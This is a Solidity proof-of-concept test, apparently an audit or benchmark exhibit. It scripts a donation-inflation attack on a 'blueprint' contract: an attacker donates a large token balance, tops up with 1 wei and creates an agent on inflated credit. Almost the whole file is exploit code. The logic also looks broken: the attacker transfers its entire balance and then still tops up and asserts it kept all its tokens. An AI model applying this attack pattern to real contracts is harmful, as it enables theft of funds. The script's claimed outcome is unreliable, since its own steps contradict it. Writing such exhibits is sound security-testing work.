// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L00_r1 is ExhibitHarness {
    address attacker = address(0xBEEF);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1_000_000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setup();

        vm.startPrank(attacker);
        // Donate to inflate contract balance
        mockToken.transfer(address(blueprint), 1_000_000e18);
        // Top up with 1 wei to get a huge credit (per claim)
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        // Create agent using inflated credit
        blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();

        // Claim: attacker paid nothing
        assertEq(mockToken.balanceOf(attacker), 1_000_000e18, "attacker paid");
    }
}
